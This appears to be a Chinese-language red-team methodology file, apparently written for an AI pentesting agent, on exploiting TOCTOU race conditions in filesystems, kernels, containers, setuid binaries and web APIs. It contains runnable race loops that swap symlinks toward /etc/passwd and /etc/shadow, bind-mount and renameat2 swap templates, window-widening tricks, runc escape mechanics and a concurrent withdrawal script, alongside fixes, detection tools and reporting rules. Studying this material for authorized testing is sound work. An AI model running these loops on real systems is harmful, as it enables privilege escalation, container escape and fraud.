# TOCTOU — 检查/使用时间差利用

> 来源：Claude-Red（MIT，SnailSploit / Kai Aizen）；本文件为中文精简与授权适配。
> 分工：Web 层竞态（Turbo Intruder、Last-Byte 同步、双花、限额绕过）见 `claude-red-race-condition.md`；本文件负责**文件系统 / 内核 / 容器 / setuid 层**，Web 层只做索引。
> 授权：只影响自己创建的对象 = L3；覆盖目标原有文件 = L4；容器逃逸到宿主 = L4。按宪法 §2/§5 判定。

## 核心模式

只要代码**先检查某个属性**（文件属主、路径目标、令牌有效性、余额），**再按该属性仍成立去操作**，中间就有窗口。你的任务是**放大窗口并替换底层对象**。

```c
// 有漏洞
if (access(path, W_OK) == 0) {     // 检查——此刻解析 "path"
    fd = open(path, O_WRONLY);     // 使用——稍后重新解析 "path"
    write(fd, attacker_data, n);
}
```

`access` 与 `open` 之间，攻击者把 `path` 换成指向 `/etc/shadow` 的符号链接：检查看到的是攻击者文件，使用却以 root 打开 shadow。

修复原则：**操作内核对象，不操作路径**——`O_NOFOLLOW`、`openat` + `AT_SYMLINK_NOFOLLOW`、对 FD `fstat`。

## 使用顺序

1. 找**检查**（syscall / 函数 / 校验步骤）和**使用**（特权动作）。
2. 确认检查与使用操作的不是同一个内核对象（FD / inode / 原子快照）。
3. 构造在检查与使用之间替换对象的原语（符号链接、mount、`mv`、并行请求）。
4. **放大窗口**：FUSE、慢文件系统、调度技巧、HTTP/2 单包。
5. 紧凑循环，确认使用后的状态对应被替换的目标。

## 1. 文件系统 TOCTOU

### 符号链接交换（经典）

```bash
# 受害程序：access() 检查后写用户指定路径
victim --output /tmp/.attacker/output

# 竞争循环
while true; do
  ln -sf /etc/passwd /tmp/.attacker/output 2>/dev/null
  ln -sf /tmp/.attacker/legit /tmp/.attacker/output 2>/dev/null
done &

while true; do victim --output /tmp/.attacker/output; done
```

### renameat2(RENAME_EXCHANGE) — 原子单帧交换

```c
syscall(SYS_renameat2, AT_FDCWD, "good", AT_FDCWD, "bad", RENAME_EXCHANGE);
```

`RENAME_EXCHANGE` 原子交换两个路径；配合 FUSE 暂停目录查找，在 Linux ≥ 3.15 上近乎确定性。

### 目录交换

受害者解析 `parent/file` 时，交换 `parent` 本身：

```bash
mv good_dir parent && mv evil_dir parent_was_good_dir
# 若受害者正在解析 parent/file，目录缓存可能钉住一侧
```

### Bind Mount / 命名空间交换

```bash
unshare -mUr
mkdir /tmp/x /tmp/y
echo benign > /tmp/x/file
mount --bind /etc/shadow /tmp/y/file
while true; do mount --move /tmp/x /tmp/m; mount --move /tmp/y /tmp/m; done
```

在容器内、用户命名空间有 `CAP_SYS_ADMIN` 时，这是多条 runc/CVE 逃逸链的基础。

## 2. 放大窗口的原语

### FUSE 慢文件系统

挂一个自己控制的 FUSE 文件系统；受害者 `open`/`stat` 时，处理器休眠：

```python
class SlowFS(Operations):
    def getattr(self, path, fh=None):
        if path == '/trigger':
            time.sleep(5)   # 拉长检查
        return os.lstat(self.root + path).__dict__
```

检查调用在受害程序内阻塞 5 秒，足够切换检查后的文件名。

### userfaultfd

```c
ioctl(uffd, UFFDIO_REGISTER, &reg);
```

注册用户态缺页区域；受害者读取用户缓冲区时，在缺页处理器暂停、换数据、恢复。Linux ≥ 5.11 需要 `vm.unprivileged_userfaultfd=1`（多数发行版默认关闭）。

### Cgroup Freeze

```bash
mkdir /sys/fs/cgroup/race
echo $victim_pid > /sys/fs/cgroup/race/cgroup.procs
echo 1 > /sys/fs/cgroup/race/cgroup.freeze
# 换文件
echo 0 > /sys/fs/cgroup/race/cgroup.freeze
```

### 单 CPU 绑定 + sched_yield

```c
cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set);
sched_setaffinity(victim_pid, sizeof(set), &set);
// 竞争线程同 CPU，上下文切换是唯一推进单位
```

## 3. 内核双重取指

内核函数两次读取同一用户态位置，攻击者在两次之间修改（userfaultfd 或另一线程）。

```c
copy_from_user(&size, &user_arg->size, 4);   // 第一次取指
if (size > MAX) return -EINVAL;
copy_from_user(buf, user_arg->data, size);   // size 再次取指？还是用本地值？仔细看
```

工具：KFENCE、Bochspwn-Reloaded、DECAF。

## 4. /proc 与 procfs 竞争

### /proc/pid/exe + ptrace

`/proc/<pid>/exe` 是魔法符号链接。特权程序在 fork+exec 后打开它时，攻击者可在慢文件系统上竞争 exec，让 exe 指向攻击者二进制。这是 CVE-2019-5736（runc）的基础。

```c
fd = open("/proc/self/exe", O_RDONLY);  // 容器内攻击者
// 宿主 runc 打开 /proc/<pid>/exe 写入 → 打开的是攻击者的 exe → 宿主 RCE
```

### /proc/pid/mem

`open("/proc/pid/mem")` 后 `lseek+write` 历史上可绕过写保护；现代内核在写入时校验 ptrace 凭据，但嵌入式内核仍有遗漏。

### /proc/pid/cwd / fd / root

这些符号链接在解引用时按目标任务命名空间解析。从兄弟容器跨命名空间解引用 `/proc/pid/root/etc/shadow` 是反复出现的漏洞类。

## 5. Setuid 二进制 TOCTOU

```c
if (!access(file, R_OK)) {       // 用 real UID 检查
    fd = open(file, O_RDONLY);   // 用 effective UID = root 打开
    sendfile(stdout, fd, ...);
}
```

`access` 与 `open` 之间交换符号链接，让非特权用户读到 root 可读文件。

**审查 setuid/setgid 的经验法则**：syscall trace 里出现两次的路径都是候选。

```bash
strace -f -e openat,access,stat,lstat,readlink ./suid_binary 2>&1 | grep "$user_input"
# 同一用户可控路径被多次解析 = TOCTOU 面
```

## 6. 容器逃逸 TOCTOU

### CVE-2019-5736（runc）— `/proc/self/exe` 覆盖

容器执行 `docker exec` 时，runc 从宿主打开 `/proc/self/exe`。把容器内二进制换成指向 `/proc/self/exe` 的符号链接，宿主 runc 会重写自己。

### CVE-2024-21626（runc “Leaky Vessels”）— 工作目录 FD 泄漏

泄漏到宿主文件系统的 FD 可通过 `WORKDIR /proc/self/fd/<n>` 继承；容器首进程持有宿主 FD，命名空间设置期间的竞争让它操作宿主路径。

### 挂载点符号链接竞争

运行时解析 bind-mount 源/目标路径时，攻击者把路径中的目录换成指向 `/` 的符号链接。常见于 K8s hostPath、Docker volume、OpenShift SCC 绕过。

## 7. Web / API TOCTOU（索引）

> 完整 Web 竞态方法见 `claude-red-race-condition.md`；这里只列 TOCTOU 视角的检查点。

### 网关的认证/授权分离

```
网关：校验 JWT（签名、exp）→ 转发给服务
服务：信任网关的 "X-User-Id" 头
```

JWT 在网关缓存与校验之间被撤销，或网关缓存“有效”结果过久 → 撤销后仍可访问。不同网关节点的缓存键混淆会放大窗口。

### 长耗时动作跳过权限重检

```python
def long_export(user, resource_id):
    check_access(user, resource_id)        # 检查
    data = stream_resource(resource_id)    # 使用——持续数分钟
    return data                            # 中途权限可能已被撤销
```

测试：下载中途撤销权限；若数据继续流出，说明缺少重检。

### 幂等键复用 + 不同请求体

```http
POST /api/withdraw  Idempotency-Key: K1  { "amount": 1 }
POST /api/withdraw  Idempotency-Key: K1  { "amount": 1000 }
```

很多实现只按 key 去重，不按 key+body 哈希 → 第二个请求返回第一个的响应，却仍执行第二个的扣款。

### 单包多请求

HTTP/2 把 N 个请求的 DATA 帧扣住，在同一个 TCP 段里发所有 END_STREAM；服务端以亚毫秒偏差并发调度 N 个处理器 → 稳定赢竞争。Burp Repeater 的 “Send group in parallel (single-packet)” 是标准原语。

### 限额/配额 TOCTOU

```python
if user.balance >= amount:    # 检查
    user.balance -= amount    # 使用——非原子读-改-写
    pay(user, amount)
```

并发 N 个请求，每个都看到扣减前余额。修复：带约束的原子扣减（`UPDATE ... WHERE balance >= amount`）。

## 8. 移动端/二进制

### Android：Intent 重定向 TOCTOU

Activity 用 `getCallingPackage()` 检查调用方，再通过 Intent 分发；检查与分发之间，攻击者交换底层 ContentProvider URI authority 的解析结果。

### iOS：NSXPC 审计令牌混淆

`audit_token_t` 应在每条 XPC 消息处理开始时捕获；若服务只捕获一次并复用，攻击者可竞争 PID 复用冒充。

## 9. 检测与工具

| 工具 | 层 | 用途 |
|---|---|---|
| `strace -e trace=file -f` | Linux syscall | 找重复路径解析 |
| `bpftrace` / `bcc` | 内核 | 大规模探测 syscall 参数 |
| ThreadSanitizer (TSan) | 用户态 C/C++ | 编译期竞争检测 |
| Helgrind / DRD | 用户态 | Pthread 竞争检测 |
| Bochspwn-Reloaded | 内核 | 双重取指检测 |
| `syzkaller` | 内核 | 覆盖率引导的竞争 fuzz |
| Burp Repeater single-packet | Web/HTTP | 并发请求竞争 |
| `racepwn` | Web | 多线程 + 时序 harness |
| Turbo Intruder | Web | 流水线并行请求 |

```bash
# 快速找二进制的文件系统 TOCTOU 面
strace -f -e trace=file ./target 2>&1 | \
  awk -F'"' '/access|stat|lstat|open|readlink/ {print $2}' | \
  sort | uniq -c | sort -rn | head
# 出现 N>1 次的路径 → TOCTOU 候选
```

## 10. 竞争循环模板

### 文件系统（C）

```c
#include <sys/syscall.h>
#include <linux/fs.h>
int main() {
    pid_t p = fork();
    if (!p) { for(;;) syscall(SYS_renameat2, -100,"a",-100,"b",RENAME_EXCHANGE); }
    for(;;) execve(victim, args, env);
}
```

### Web（Python，HTTP/2 单包）

```python
import httpx, anyio
async def race():
    async with httpx.AsyncClient(http2=True) as c:
        async with anyio.create_task_group() as tg:
            for _ in range(30):
                tg.start_soon(c.post, "https://app/withdraw", json={"amount": 100})
anyio.run(race)
```

TLS 上要可靠，优先用 Burp 的 single-packet（HTTP/2 last-byte 同步）。

## 11. 报告与定级

TOCTOU 的严重度取决于：窗口大小（确定性 vs 概率）、所需位置（本地用户/容器/已认证远程）、使用后的原语（文件写/认证绕过/资金）。一个“万分之一概率拿 root”的竞争，配上窗口放大原语后，和“确定性拿 root”是同一个 finding。必须展示：

1. 最小复现；
2. 使用的窗口放大原语；
3. 观测到的成功率；
4. 达成的后利用原语。

**证据要求**：竞争成功的使用后状态（文件内容、权限、返回体）+ 竞争循环日志 + 窗口放大方式；单一成功样本不够，至少记录成功率与失败样本。
